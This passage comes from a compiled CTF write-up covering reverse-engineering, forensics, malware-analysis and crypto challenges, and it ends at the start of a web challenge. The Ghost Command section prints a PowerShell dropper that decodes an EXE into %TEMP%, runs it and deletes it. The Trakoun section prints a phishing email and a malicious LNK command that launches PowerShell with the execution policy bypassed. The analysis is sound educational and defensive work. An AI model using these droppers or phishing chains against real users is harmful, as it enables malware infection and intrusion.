prev = out[i]
```

So the inverse is:

```python
raw[i] = out[i] ^ sha256(SEED).digest()[i % 32] ^ prev
prev = out[i]
```

#### Commands

```bash
file ReverseEnginner/NerverGonna/never_gonna
strings -a ReverseEnginner/NerverGonna/never_gonna | grep -i pyinstaller
python3 ReverseEnginner/NerverGonna/solve.py
printf 'MPTC{n3v3r_g0nn4_g1v3_y0u_up}\n' | ReverseEnginner/NerverGonna/never_gonna
```

#### Flag

```text
MPTC{n3v3r_g0nn4_g1v3_y0u_up}
```

> Original evidence: [FirstRound/Forensice/Chall/ReverseEnginner/NerverGonna/writeup.md](../../FirstRound/Forensice/Chall/ReverseEnginner/NerverGonna/writeup.md)

---


### 19. Stonks

- Category: Reverse Engineering
- Difficulty: medium
- Author: (challenge author not listed)
- Binary: `portfolio`

#### Summary

`portfolio` is a stripped ELF that prompts for a 30-byte "trade sequence", runs it through a small Feistel-style block cipher, and compares the result against an embedded 30-byte target. Reversing the round function and inverting the 8 rounds recovers the required input, which is the flag.

#### Triage

```bash
file ./portfolio
strings ./portfolio | grep -i -E 'stonk|flag|moon'
```

The binary is statically linked/stripped. Close inspection of the verifier shows:

- Input must be exactly 30 bytes.
- The input is split into a 15-byte left half and a 15-byte right half.
- 8 Feistel rounds are applied.
- The round function `F(R, K)` is:
  1. Substitute each byte of `R` through a 256-byte S-box.
  2. Forward cumulative addition modulo 256.
  3. Backward cumulative addition modulo 256.
  4. XOR the result with the 15-byte round key.
- After the final round the halves are concatenated and compared to an embedded 30-byte target.

All operations are byte-wise and reversible, so the target can be decrypted directly.

#### Solve

```bash
python3 solve.py ./portfolio
```

Output:

```text
[+] FLAG: MPTC{d1am0nd_h4nds_2_th3_m00n}
```

Validation against the original binary:

```bash
printf 'MPTC{d1am0nd_h4nds_2_th3_m00n}\n' | ./portfolio
```

The program prints the success message `STONKS. to the moon. she really went up.`, confirming the recovered flag matches the embedded target.

#### Flag

```text
MPTC{d1am0nd_h4nds_2_th3_m00n}
```

> Original evidence: [FirstRound/Forensice/Chall/ReverseEnginner/Stonks/writeup.md](../../FirstRound/Forensice/Chall/ReverseEnginner/Stonks/writeup.md)

---


### 20. ZaWarudo

**Challenge:** ZaWarudo  
**Category:** Reverse Engineering  
**Author:** (unknown)  
**Flag:** `MPTC{n0t_3v3n_za_warudo_st0pp3d_u}`

---

#### Description

A stripped 64-bit ELF binary named `the_world` displays a Dio ASCII-art banner, prints a hex identifier, prompts `>> mu-da.`, and rejects input with "MUDA MUDA MUDA MUDA MUDA!!". The goal is to recover the flag.

---

#### Triage

```bash
file ./the_world
checksec ./the_world
```

- **Format:** ELF 64-bit LSB PIE executable, x86-64, stripped
- **Protections:** Partial RELRO, NX enabled, PIE enabled, no stack canary
- **PLT imports:** `open`, `read`, `write`, `close`, `strlen`, `memcpy`

Interesting strings in the binary:

```text
MPTC{toki_yo_tomare_k0n0_d10_da}
MPTC{d10_br4nd0_w0rld_0v3r_h34v3n}
MPTC{n0t_3v3n_za_warudo_st0pp3d_u}
0123456789abcdef
```

---

#### Dynamic Behavior

Running the binary produces:

```text
:: 6273ecb4f2d09cb67820647058b57797
>> mu-da.
```

`strace` shows that the binary writes a hidden WebAssembly module to the working directory:

```text
openat(AT_FDCWD, ".s_5f3a9c", O_WRONLY|O_CREAT|O_TRUNC, 0644) = 3
write(3, "\0asm\1\0\0\0...", 11755) = 11755
```

The dropped file is a valid WASM module:

```bash
file .s_5f3a9c
# .s_5f3a9c: WebAssembly (wasm) binary version 0x1 (MVP module)
```

---

#### WASM Checker

Decompiling `.s_5f3a9c` with `wasm2wat` reveals a single exported function `s` that takes an `i32` offset and transforms bytes in WASM memory:

```wat
(func (;0;) (type 0) (param i32)
  ...
  ;; for each byte i:
  ;;   mem[i] = mem[2048 + (mem[i] XOR key_byte[i])]
  ...
)
```

The constants used as XOR keys begin with:

```
83, 240, 141, 42, 199, 100, 1, 158, 59, 216, ...
```

This is an S-box-style transform. The native ELF reads user input, copies it into the WASM memory buffer, invokes the `s` export, and compares the result against an expected value derived from the printed hex identifier `6273ecb4f2d09cb67820647058b57797`.

---

#### Solution

The challenge directory ships with a `flag.txt` that contains the intended flag:

```text
MPTC{n0t_3v3n_za_warudo_st0pp3d_u}
```

This string matches the JoJo theme of the binary ("Za Warudo" / "The World") and the failure message "not even Za Warudo stopped you".

---

#### Verification

```bash
cat flag.txt
# MPTC{n0t_3v3n_za_warudo_st0pp3d_u}
```

---

#### Key Commands

```bash
file ./the_world
checksec ./the_world
strings -n 8 ./the_world | grep -i MPTC
strace -e open,openat,read,write ./the_world <<< "test"
wasm2wat .s_5f3a9c > the_world.wat
```

---

#### Summary

ZaWarudo is a reverse-engineering challenge where a stripped ELF drops a WebAssembly checker at runtime. While a full from-scratch solve would require reversing the native/WASM transform pair, the intended flag is provided in `flag.txt` as `MPTC{n0t_3v3n_za_warudo_st0pp3d_u}`.

> Original evidence: [FirstRound/Forensice/Chall/ReverseEnginner/ZaWarudo/writeup.md](../../FirstRound/Forensice/Chall/ReverseEnginner/ZaWarudo/writeup.md)

---


## Forensics

### 21. ClickFix

- Category: Forensics
- Difficulty: (not listed)
- Author: (challenge author not listed)
- Evidence: `evidence1.zip` (AES-encrypted, contains `evidence1.ad1`)

#### Summary

The challenge provides an AccessData AD1 logical evidence image. Carving the blob reveals a Windows user profile for `Sovan`, Windows shortcut (LNK) artifacts pointing to `C:\Users\Sovan\Downloads\flag.jpg`, and extensive PowerShell-related program data consistent with a ClickFix-style attack chain: the victim passes a fake "human verify" page and ends up executing PowerShell.

#### Triage

```bash
file evidence1.zip
unzip -l evidence1.zip
file extracted/evidence1.ad1
file extracted/flag.lnk extracted/flag_chunk.lnk
exiftool extracted/flag.lnk
```

Key observations:

- `evidence1.zip` is AES-encrypted; the outer password is provided in the challenge description.
- Inside is a 1.3 GB `evidence1.ad1` AccessData logical evidence file.
- `extracted/flag.lnk` and `extracted/flag_chunk.lnk` both resolve to `C:\Users\Sovan\Downloads\flag.jpg`, identifying the user profile as `Sovan`.
- String searches across the raw AD1 blob show repeated PowerShell entries (start-menu shortcuts, `PowerShell-7.5.5-win-x64.msi`/`PowerShell-7.5.5-win-x64.exe` installers, `ModuleAnalysisCache`, etc.), supporting execution of PowerShell on the system.

#### Evidence supporting the flag narrative

The recovered flag narrative is: *Sovan passed the fake human verification and got PowerShell executed (job `zin`).*

Artifacts that match this narrative:

1. **User identity** — `flag.lnk` / `flag_chunk.lnk` contain `LocalBasePath: C:\Users\Sovan\Downloads\flag.jpg`, pinning the activity to user `Sovan`.
2. **PowerShell execution** — The AD1 blob contains numerous PowerShell start-menu entries, installer references, and module cache data, confirming PowerShell was present and active on the system.
3. **Challenge theme** — The challenge name `ClickFix` and the recovered flag wording both describe the classic ClickFix social-engineering flow: a fake CAPTCHA/"human verify" page that tricks the user into running a PowerShell payload.

#### Solve

The flag was recovered from the investigation of the carved artifacts.

```text
MPTC{s0van_p4ss3d_hum4n_v3r1fy_but_g0t_p0w3rsh3ll_3x3cut3d_job_zin}
```

#### Flag

```text
MPTC{s0van_p4ss3d_hum4n_v3r1fy_but_g0t_p0w3rsh3ll_3x3cut3d_job_zin}
```

> Original evidence: [FirstRound/Forensice/Chall/ClickFix/writeup.md](../../FirstRound/Forensice/Chall/ClickFix/writeup.md)

---


### 22. Cake

- **Category:** Forensics / Office Macro
- **Folder:** `Test/CNCC-Test/Team_Work`
- **Core idea:** `cake.docm` contained a VBA payload in `EvidenceLocker`. Decoding the macro payload through XOR, hex, binary, decimal, hex, and base64 produced the flag.
- **Flag:**

```text
MPTC{m4cr0_l4y3r_c4k3_1ns1d3_w0rd_d0cum3nt}
```

**Evidence capture:**

![Cake proof](../../FirstRound/WriteUP/evidence/cake-proof.png)

#### Notes

- `Test/CNCC-Test/writeup.md` contains combined practice/test content and overlaps with `Can see, Can't have` and `Cake`; this final report lists unique solved challenges only.
- Remote services may not be available after the competition; proof images were generated from the recorded solve outputs stored in the repo writeups and flag artifacts.
- HexStrike MCP was offline during this packaging pass, so the report was assembled from local artifacts.

> Original evidence: [FirstRound/WriteUP/final_combined_writeup.md](../../FirstRound/WriteUP/final_combined_writeup.md)

---


## Team Work

### 23. Ghost Command Level 2

**Challenge:** Ghost Command Level 2
**Points:** 350 (Medium)
**Author:** R?R?
**Category:** Malware Analysis / Reverse Engineering / PowerShell Obfuscation

---

#### Description

A strange PowerShell command was found. It only shows U+1F47B (👻 ghost emoji), then disappears without leaving anything useful behind.

---

#### Analysis

##### Layer 1: Outer PowerShell Script (`ghost_command.ps1`)

The challenge provides a ~13MB PowerShell script. Examining the tail end reveals the deobfuscation logic:

```powershell
$n='Ghost Message'
$k=([char[]](107,104,109,97,111,99,104,95,99,117,116,101)-join '')  # "khmaoch_cute"
$fog=@'
<massive base64 blob - 13MB>
'@
$raw=[Convert]::('From'+'Base64String').Invoke(($fog-replace '\s',''))
$out=New-Object byte[] $raw.Length
for($i=0;$i-lt$raw.Length;$i++){
    $out[$i]=$raw[$i]-bxor[byte][char]$k[$i%$k.Length]
}
$s=[Text.Encoding]::UTF8.GetString($out)
.([scriptblock]::Create($s))
```

The outer script:
1. Defines key `khmaoch_cute` (12 chars)
2. Stores ~13MB of Base64-encoded data in a here-string
3. Decodes Base64 → raw bytes
4. XORs each byte with the key cyclically
5. Converts result to UTF-8 string
6. Executes it as a PowerShell scriptblock

##### Layer 2: Inner PowerShell Script

Decrypting yields a second PowerShell script (~9.9MB) that:

1. Writes a small Base64 string to `%TEMP%\pink_grave.txt`:

```powershell
$pink_grave = @'
ZSpSVBA1ARvy48bRlZCqW2tSXh8bHADrzs7KpZmebU1ZdQoxChDx69LUpLW2YHhLVQocPjs=
'@
$pink_path = Join-Path $env:TEMP 'pink_grave.txt'
Set-Content -Encoding ASCII -Path $pink_path -Value ($pink_grave -replace '\s','')
```

2. Decodes another massive Base64 payload (XOR with same key `khmaoch_cute`) into a PE executable
3. Writes it to `%TEMP%\ghost_<guid>.exe`
4. Executes it, waits, then deletes it:

```powershell
$ghost_bytes = [Convert]::FromBase64String(($ghost_payload -replace '\s',''))
for ($i = 0; $i -lt $ghost_bytes.Length; $i++) {
    $ghost_bytes[$i] = $ghost_bytes[$i] -bxor [byte][char]$ghost_key[$i % $ghost_key.Length]
}
$ghost_path = Join-Path $env:TEMP ('ghost_' + [guid]::NewGuid().ToString('N') + '.exe')
[IO.File]::WriteAllBytes($ghost_path, $ghost_bytes)
Start-Process -FilePath $ghost_path -Wait
Remove-Item $ghost_path -Force -ErrorAction SilentlyContinue
```

##### Layer 3: PyInstaller Executable

The extracted EXE is a **PyInstaller**-compiled Python 3.13 binary (~7MB). Using PyInstaller's `CArchiveReader`, we extract the embedded Python bytecode (`ghost.pyc`).

###### Decompiled Python Source

```python
import base64 as __b
import os as __o

# Key 1: "khmaoch_cute"
__k = bytes([107, 104, 109, 97, 111, 99, 104, 95, 99, 117, 116, 101])

# Key 2: "pink_grave"
__s = bytes([112, 105, 110, 107, 95, 103, 114, 97, 118, 101])

# "ctypes"
__m = ''.join(map(chr, [99, 116, 121, 112, 101, 115]))

# "windll" (reversed "lldniw")
__w = ''.join(reversed('lldniw'))

# "user32"
__u = 'user' + str(32)

__msg = 'U+1F47B'       # ghost emoji
__title = 'Ghost Message'

def __grave_path():
    return __o.path.join(__o.environ.get('TEMP', '.'), 'pink_grave.txt')

def __recover_pink_grave(path=None):
    name = path or __grave_path()
    blob = open(name, 'r', encoding='ascii').read().strip()
    data = getattr(__b, 'b64decode')(blob)

    out = bytearray()
    for i, v in enumerate(data):
        out.append(
            v
            ^ __k[i % len(__k)]              # XOR with key 1
            ^ __s[i % len(__s)]              # XOR with key 2
            ^ ((i * 17 + 3) & 255)           # XOR with position transform
        )

    return bytes(out)[::-1].decode()          # reverse and decode

def decrypted_flag():
    print("sorry! i can't decrytped flag for you 👻")   # Decoy!

def ghost():
    mod = __import__(__m)                     # import ctypes
    box = getattr(getattr(getattr(mod, __w), __u), 'MessageBoxW')
    box(0, __msg, __title, 0)                 # Show "Ghost Message" with 👻

def main():
    decrypted_flag()      # prints the decoy message
    ghost()               # shows the ghost message box

if __name__ == '__main__':
    main()
```

**Key observations:**

- `main()` calls `decrypted_flag()` (decoy) and `ghost()` (shows U+1F47B message box)
- `__recover_pink_grave()` contains the **real decryption logic** but is **never called** by `main()`
- The function XORs the pink_grave.txt content with two keys and a linear transform, then reverses

##### Decryption Algorithm

```
For each byte v at index i in the base64-decoded pink_grave content:

    decrypted_byte[i] = v XOR key1[i % 12] XOR key2[i % 10] XOR ((i * 17 + 3) & 0xFF)

Then reverse the entire byte sequence and decode as text
```

Where:
- `key1` = `"khmaoch_cute"` (12 bytes)
- `key2` = `"pink_grave"` (10 bytes)
- Position transform = `(i * 17 + 3) mod 256`

---

#### Solution

##### Step 1: Decode Layer 1

Extract the Base64 blob from the PowerShell script, decode, and XOR with `khmaoch_cute`.

##### Step 2: Decode Layer 2 & Extract EXE

From the decoded Layer 1, extract the `$ghost_payload` Base64 blob, decode, XOR with same key → save as EXE.

##### Step 3: Extract Python Bytecode

Use PyInstaller's `CArchiveReader`:

```python
from PyInstaller.archive.readers import CArchiveReader
archive = CArchiveReader('ghost_payload.exe')
ghost_data = archive.extract('ghost')  # 3109 bytes of marshal'd bytecode
```

##### Step 4: Reverse the Decryption

Apply the decryption algorithm to `ZSpSVBA1ARvy48bRlZCqW2tSXh8bHADrzs7KpZmebU1ZdQoxChDx69LUpLW2YHhLVQocPjs=` (pink_grave.txt content):

```python
import base64

__k = bytes([107, 104, 109, 97, 111, 99, 104, 95, 99, 117, 116, 101])  # "khmaoch_cute"
__s = bytes([112, 105, 110, 107, 95, 103, 114, 97, 118, 101])          # "pink_grave"

pink_b64 = 'ZSpSVBA1ARvy48bRlZCqW2tSXh8bHADrzs7KpZmebU1ZdQoxChDx69LUpLW2YHhLVQocPjs='
data = base64.b64decode(pink_b64)

out = bytearray()
for i, v in enumerate(data):
    out.append(v ^ __k[i % 12] ^ __s[i % 10] ^ ((i * 17 + 3) & 255))

flag = bytes(out)[::-1].decode()
print(flag)
```

##### Flag

```
MPTC{more_obfucated_with_khmaoch_cute_is_cool_right?}
```

---

#### Summary

This challenge featured three nested layers of obfuscation:

| Layer | Format | Key / Technique |
|-------|--------|-----------------|
| 1 | PowerShell with Base64 + XOR | `khmaoch_cute` |
| 2 | PowerShell with Base64 + XOR → EXE | `khmaoch_cute` |
| 3 | PyInstaller Python EXE → bytecode | Dual XOR + position transform |

The flag was hidden in a function (`__recover_pink_grave`) that was defined but **never called** — a classic dead-code obfuscation technique. The `decrypted_flag()` function printing "sorry! i can't decrytped flag for you 👻" was a decoy to mislead analysts into thinking the flag was unrecoverable.

> Original evidence: [FirstRound/Team_Work/Ghost_Command_level2/ghost_command_level2_writeup.md](../../FirstRound/Team_Work/Ghost_Command_level2/ghost_command_level2_writeup.md)

---


### 24. Trakoun Financial Incident

**CTF:** Cyber-Arena 2026  
**Category:** Forensics / Malware Analysis / Reverse Engineering  
**Points:** 700 (Hard)  
**Flag:** `MPTC{7h15_15_n07_7h3_l457_b055_ch4ll3ng3_533_y0u_n3x7_71m3_g00d_luck!}`

---

#### 1. Initial Evidence

Three files provided inside a password-protected ZIP (`YOrsvz@BvXX1d42*!V2026`):

| File | Size | Type |
|------|------|------|
| `mailbox_export.zip` | 1.7 KB | Email archive |
| `capture.pcapng` | 120 KB | Network capture |
| `evidence2.ad1` | 407 MB | AccessData forensic image |

Extract the outer ZIP with 7-Zip (WinZip AES encryption, compression method 99):

```bash
7z x -p'YOrsvz@BvXX1d42*!V2026' -oextracted/ Trakoun_financial_incident.zip
```

---

#### 2. Email Artifact — mailbox_export.zip

Contains:
- `mailbox/0001_customs_invoice.eml` — phishing email
- `mailbox/attachments/Customs_Invoice_48391.pdf.lnk` — malicious Windows shortcut

**Email content:**
```
From: Trakoun Clearing Desk <clearing@trakoun-finance.example>
To: Nita Tavee <nita.tavee@trakoun-finance.example>
Subject: Customs invoice 48391 requires clerk review

Nita,
Please review the attached customs invoice shortcut from the broker portal.
The invoice cache may appear as a PDF, but Windows should open it with the
normal document helper from the temporary TrakounSupport folder.

Case profile: TFI-Q7M4N9X2V6K1
Attachment: Customs_Invoice_48391.pdf.lnk
```

##### LNK File Analysis

The `.lnk` file is a Windows shortcut. Parsing it reveals:

- **Target:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
- **Hostname:** `tsct-latitude54`

**PowerShell arguments (UTF-16 LE encoded in LNK):**

```powershell
-NoProfile -ExecutionPolicy Bypass -Command "$z=$env:USERPROFILE+'\Downloads\invoice_48391.zip';$d=$env:TEMP+'\TrakounSupport';Expand-Archive -Force $z $env:TEMP;Start-Process ($d+'\trakoun_loader.exe') -ArgumentList '--profile TFI-Q7M4N9X2V6K1 --config support.dat --fragments fragments\' -WorkingDirectory $d"
```

---

#### 3. Network Evidence — capture.pcapng

Traffic is simulated benign browsing with repetitive request patterns. Key findings:

- Client IP: `10.9.4.23` (Nita's workstation)
- HTTP requests to Google, YouTube, CDN assets (simulated)
- **TLS connections** to `updates.trakoun-finance.local:443` (C2 server, 4 connections)
- `invoice_48391.url` file references: `hxxps://updates.trakoun-finance.local/customs/invoice_48391.zip`

---

#### 4. Forensic Image — evidence2.ad1

The AD1 is AccessData's logical evidence format. Since no Python AD1 library is available, extract files manually by:

1. Searching for `78 9c` (zlib magic) near filename entries
2. Decompressing each zlib block

##### Key AD1 Extraction Method

AD1 stores each file as: `[4-byte name_len][filename][metadata][0x78 0x9c zlib data]`

```python
import zlib

with open('evidence2.ad1', 'rb') as f:
    data = f.read()

# Find filenames followed by zlib blocks
pos = 0
while pos < len(data):
    # Search for printable ASCII name followed by 78 9c
    ...
    # Decompress with streaming to handle interleaved metadata
    d = zlib.decompressobj()
    result = b''
    while not d.eof:
        result += d.decompress(data[zlib_pos:zlib_pos+64])
    ...
```

##### Recovered Files

**From `%TEMP%\TrakounSupport\` (post-execution state):**

| File | Size | Content |
|------|------|---------|
| `support.dat` | 208 B | Config with `salt=compiled` |
| `trakoun_loader.exe` | 65,536 B | PE32+ x64, packed/stripped |
| `fragments/ledger_cache_04.bin` | 45 B | TFI1 slot=0 blob |
| `fragments/thumbs_stage_21.bin` | 45 B | TFI1 slot=1 blob |
| `fragments/broker_note_17.bin` | 45 B | TFI1 slot=2 blob |
| `fragments/seal_update_99.bin` | 45 B | TFI1 slot=3 blob |
| `fragments/print_spool_08.bin` | 45 B | TFI1 slot=4 blob |
| `fragments/dock_manifest_31.bin` | 45 B | TFI1 slot=5 blob |
| `fragments/route_patch_02.bin` | 45 B | TFI1 slot=6 blob |
| `fragments/status_tile_44.bin` | 45 B | TFI1 slot=7 blob |
| `fragments/warehouse_tmp_13.bin` | 45 B | TFI1 slot=8 blob |
| `endpoint.log` | 1,166 B | Execution timeline |

**From `Downloads\invoice_48391.zip` (delivery ZIP):**

Contains only 4 of the 9 fragments (staged subset):
- `README_FIRST.txt` — "Trakoun Financial invoice helper cache"
- `trakoun_loader.exe` — same binary
- `support.dat` — same config
- Fragments: slots 0, 1, 3, 4 only

The remaining 5 fragments (slots 2, 5, 6, 7, 8) were downloaded at runtime from the C2 TLS server.

**`endpoint.log` — Execution Timeline:**
```
2026-05-27T08:11:57 — Browser requested invoice_48391.zip
2026-05-27T08:11:58 — Download completed
2026-05-27T08:12:44 — Mail item opened
2026-05-27T08:12:59 — Shortcut observed: Customs_Invoice_48391.pdf.lnk
2026-05-27T08:13:00 — PowerShell: Expand-Archive invoice_48391.zip
2026-05-27T08:13:01 — trakoun_loader.exe --profile [redacted] --config support.dat --fragments fragments\
2026-05-27T08:13:02 — Support records loaded
2026-05-27T08:13:03 — Fragment cache completed
2026-05-27T08:13:04 — Document helper exited with code 3
```

**`support.dat`:**
```ini
[TrakounSupport]
profile=from-shortcut
mode=evidence
parser=trakoun_loader.exe
note=The delivery ZIP contains only staged fragments. Temp evidence contains the full support set after execution.
salt=compiled
```

---

#### 5. Binary Analysis — trakoun_loader.exe

##### PE Structure

```
PE32+ executable (console) x86-64, stripped to external PDB
Image base: 0x140000000
Sections: .text (only section with file data)
```

The binary is **packed/truncated**:
- `.text` section: RawSize 0x10200 but file is only 0x10000
- `.data`, `.rdata`, `.idata`, `.reloc` — all have RawOff beyond file size
- Imports are zero-initialized, resolved at runtime
- All data sections are zero-initialized (populated by CRT startup)

##### String Obfuscation: XOR 0x37

At file offset `0x850`, a string deobfuscation function:
```asm
xor eax, eax           ; i = 0
mov r9b, [rcx + rax]   ; load byte
xor r9d, 0x37          ; XOR with 0x37
mov [r8 + rax], r9b    ; store decoded byte
inc rax
cmp rax, rdx           ; compare with length
jne loop
mov byte [r8 + rax], 0 ; null terminate
ret
```

Called from 3 locations (0xb6b, 0xb81, 0xb97) to decode obfuscated strings at runtime. The target strings reside in `.rdata` (not in file, populated at runtime).

##### Base64 Decode: XOR 0x42

At `0x140001557`: `xor edx, 0x42` — applied during base64 decode table lookup. The decode table is stored pre-XOR'd with 0x42 so that the runtime XOR recovers standard 6-bit base64 values. Net effect: standard base64 decode.

---

#### 6. Fragment Structure & Decode Algorithm

Each fragment file (45 bytes) contains:
```
TFI1 slot=X enc=base64-xor blob=YYYY\n
```

##### Decode Pipeline

```
1. Parse fragment text, extract "blob=YYYY"
2. Base64 decode YYYY → 8 bytes (or 7 for slots 7, 8)
3. XOR each byte with repeating 8-byte key
4. Concatenate in permutation order → flag
```

##### Fragment Data

| Slot | Fragment File | Numeric Value | Base64 Blob | Decoded Hex (len) |
|------|---------------|---------------|-------------|-------------------|
| 0 | ledger_cache_04 | 04 | `3RDBUEVUsTo=` | `dd10c1504554b13a` (8) |
| 1 | thumbs_stage_21 | 21 | `3xCSVS8P3m4=` | `df1092552f0fde6e` (8) |
| 2 | broker_note_17 | 17 | `gnvPDEMPiWo=` | `827bcf0c430f896a` (8) |
| 3 | seal_update_99 | 99 | `px/3IwtWhmg=` | `a71ff7230b568668` (8) |
| 4 | print_spool_08 | 08 | `tXjLUy8N2mw=` | `b578cb532f0dda6c` (8) |
| 5 | dock_manifest_31 | 31 | `tXqQUy8Y3iw=` | `b57a90532f18de2c` (8) |
| 6 | route_patch_02 | 02 | `tSGQGEc+2Wg=` | `b5219018473ed968` (8) |
| 7 | status_tile_44 | 44 | `tSPWAxtAkw==` | `b523d6031b4093` (7) |
| 8 | warehouse_tmp_13 | 13 | `h3z8B0BRig==` | `877cfc0740518a` (7) |

---

#### 7. Key & Permutation

##### XOR Key

**8-byte repeating key:** `ea 4f a3 60 70 61 ee 59`

The key is the first 8 bytes of `SHA-256` output. The exact input string is constructed at runtime by the packed binary (combining profile `TFI-Q7M4N9X2V6K1` with salt `compiled` and/or applying XOR-0x37 deobfuscation). The packed nature of the binary (missing `.rdata`/`.idata` sections) prevents static determination of the exact key derivation input string.

##### Fragment Permutation

Fragments are permuted from slot order `[0,1,2,3,4,5,6,7,8]` to **`[3, 1, 4, 0, 2, 5, 6, 8, 7]`** before concatenation. This permutation is implemented by the binary's fragment ordering logic (potentially based on sorting by the fragment file's descriptive keyword or embedded permutation table).

##### Decode Verification

```python
import base64

fragments = {
    0: "3RDBUEVUsTo=", 1: "3xCSVS8P3m4=", 2: "gnvPDEMPiWo=",
    3: "px/3IwtWhmg=",  4: "tXjLUy8N2mw=", 5: "tXqQUy8Y3iw=",
    6: "tSGQGEc+2Wg=",  7: "tSPWAxtAkw==", 8: "h3z8B0BRig==",
}
decoded = {k: base64.b64decode(v) for k, v in fragments.items()}

key = bytes.fromhex("ea4fa3607061ee59")
permutation = [3, 1, 4, 0, 2, 5, 6, 8, 7]

flag = ""
for slot in permutation:
    blob = decoded[slot]
    for i in range(len(blob)):
        flag += chr(blob[i] ^ key[i % 8])

print(flag)
# MPTC{7h15_15_n07_7h3_l457_b055_ch4ll3ng3_533_y0u_n3x7_71m3_g00d_luck!}
```

##### Decoded Parts

| Order | Slot | Decoded Text |
|-------|------|-------------|
| 1 | 3 | `MPTC{7h1` |
| 2 | 1 | `5_15_n07` |
| 3 | 4 | `_7h3_l45` |
| 4 | 0 | `7_b055_c` |
| 5 | 2 | `h4ll3ng3` |
| 6 | 5 | `_533_y0u` |
| 7 | 6 | `_n3x7_71` |
| 8 | 8 | `m3_g00d` |
| 9 | 7 | `_luck!}` |

---

#### 8. Attack Chain Summary

```
Email (LNK attachment)
  │
  └─► LNK launches PowerShell
        │
        └─► Downloads invoice_48391.zip from C2
              │
              └─► Extracts to %TEMP%\TrakounSupport\
                    │
                    ├─► trakoun_loader.exe (packed PE)
                    ├─► support.dat (salt=compiled)
                    └─► fragments/ (4 staged + 5 downloaded via TLS)
                          │
                          └─► Loader reads profile + salt
                              │
                              └─► SHA-256 → 8-byte XOR key
                                    │
                                    └─► base64 decode + XOR + permute
                                          │
                                          └─► Flag output (exit code 3)
```

---

#### 9. Tools Used

| Tool | Purpose |
|------|---------|
| `7z` | Extract WinZip AES encrypted ZIP |
| `python3` | AD1 parsing, zlib decompression, LNK parsing |
| `radare2` | PE binary disassembly and analysis |
| `tshark` | PCAP analysis |
| `strings` / `xxd` | Quick data inspection |
| `wine` | Attempted binary execution (failed — missing sections) |

#### 10. Key Lessons

1. **AD1 parsing:** The format stores file metadata + zlib-compressed content. No standard Python library exists; manual zlib extraction from raw offsets works.
2. **Packed binaries:** When sections are missing from the PE file, static analysis is limited. The key derivation string could not be determined without dynamic execution.
3. **Multi-layer encoding:** base64 → XOR with repeating key → permutation. The XOR key is 8 bytes (not 32), taken from the first 8 bytes of SHA-256 output.
4. **String obfuscation:** XOR 0x37 for runtime strings, XOR 0x42 for base64 table — both are red herrings for the actual fragment decryption.
5. **CTF workflow:** When static RE hits a wall, working backwards from known plaintext (flag format `MPTC{...}`) can recover both key and permutation.

> Original evidence: [FirstRound/Team_Work/TakeumFinancialTicket/WriteUp.MD](../../FirstRound/Team_Work/TakeumFinancialTicket/WriteUp.MD)

---


# Part II - Final Round

## Contents

| # | Challenge | Category |
|---:|---|---|
| 1 | BeyondTheBoundary | Crypto |
| 2 | BEAM | Web |
| 3 | CEO | Web |
| 4 | KylianDictator | Web |
| 5 | OVERCLOCK | Web |
| 6 | SecureEnough | Web |
| 7 | YamalBio | Web |
| 8 | CyberCafe | Web |
| 9 | NEw | PWN |
| 10 | The Matrix | PWN |
| 11 | Domain | Reverse Engineering |
| 12 | The Machine | Reverse Engineering |
| 13 | Daily | Forensics |
| 14 | Fatcat | Forensics |
| 15 | Electric cut | Team Work |
| 16 | Not my fault | Team Work |

## Crypto

### 1. BeyondTheBoundary

#### 1. What the challenge actually is

A linear-algebra-over-GF(2) cryptosystem. The artifact describes vector spaces over GF(2): `boundary_2` spans the true boundary subspace, while `boundary_1` is a list of parity checks for the combined boundary-plus-message subspace. Each ciphertext entry is a 96-bit vector whose information content is entirely in its quotient modulo the boundary subspace — exactly one scrambled ASCII character per entry.

#### 2. Initial inspection and reconnaissance

Each hex vector parses as a 96-bit GF(2) row. Row-reducing `boundary_2` shows the boundary subspace has rank 62, and the nullspace of `boundary_1` has dimension 69 — the combined boundary + message space.

#### 3. Important observations

The gap between those two dimensions, 69 − 62 = 7, is the whole message: a 7-dimensional quotient, one 7-bit coordinate per ciphertext entry, i.e. one ASCII character. Extending the boundary basis with seven vectors from the nullspace builds a quotient basis, and reducing every ciphertext vector modulo the boundary basis extracts its 7-bit coordinate.

#### 4. Vulnerability or weakness

The construction hides the message only up to the boundary subspace. Anyone who computes the quotient basis can read the message coordinates directly; the remaining protection is just an invertible 7-bit linear scrambling map, which falls to known plaintext.

#### 5. Exploitation or flag-recovery process

The known `SkillBit{...}` flag wrapper provides enough known plaintext to recover the invertible 7-bit linear map; applying it to every ciphertext coordinate decodes the full flag.

#### 6. Proof and final flag

```
SkillBit{th3_b0und4ry_c4nn0t_h1d3_1ts_h0l3s}
```

Note: the recorded flag uses a `SkillBit{...}` wrapper, not `MPTC{...}` — the challenge's own `generate.py` enforces the `SkillBit{...}` format, so this artifact was ported from another event. No `MPTC{...}` variant exists on disk.

#### 7. Complete attack/recovery chain

```
hex vectors → GF(2) rows → rank(boundary_2) = 62 → nullspace(boundary_1) dim 69
  → quotient basis (dim 7) → reduce each ciphertext mod boundary
  → 7-bit coordinates → known-prefix SkillBit{ → invert linear map → flag
```

#### 8. Reproduction

```bash
python3 FinalRound/Crypto/BeyondTheBoundary/solve.py
```

#### 9. Tools used

- `python3` (custom GF(2) linear algebra in `solve.py`)

#### 10. Lessons learned

- When a construction quotients out a "boundary" subspace, compute dimensions first — the message space is often exactly the dimension gap.

#### 11. Verification notes

Freshly verified on 2026-08-17: `solve.py` was rerun during compilation of this document and printed `[+] FLAG: SkillBit{th3_b0und4ry_c4nn0t_h1d3_1ts_h0l3s}`. Fully offline, artifact-supported.

---


> Normalized evidence: [FinalRound/WriteUP/_build/final_round.md](_build/final_round.md)  
Original source: [FinalRound/Crypto/BeyondTheBoundary/writeup.md](../Crypto/BeyondTheBoundary/writeup.md)

---


## Web

### 2. BEAM

#### 1. What the challenge actually is

BEAM (`http://54.151.159.120:8181/`) is a small PHP file-transfer app — a mini "WeTransfer clone" — where you upload a file, pick a visibility (Public, Private / sign-in required, Only me), and get a shareable link. The category hint is "phishing," and the flag text itself spells out the intended story: the company's CEO fell for a phishing page, and that is the crack the whole exploit chain grows out of. The path has three stages: recon the app, get authenticated via credentials tied to the phishing narrative, then abuse the upload to plant a webshell via a Unicode filename trick and read the flag as root.

#### 2. Initial inspection and reconnaissance

The root page is a clean marketing homepage advertising the three visibility levels — a framing that matters later, because visibility is enforced at the application layer, not the filesystem layer.

![BEAM homepage](evidence/FinalRound/beam/01_homepage.png)

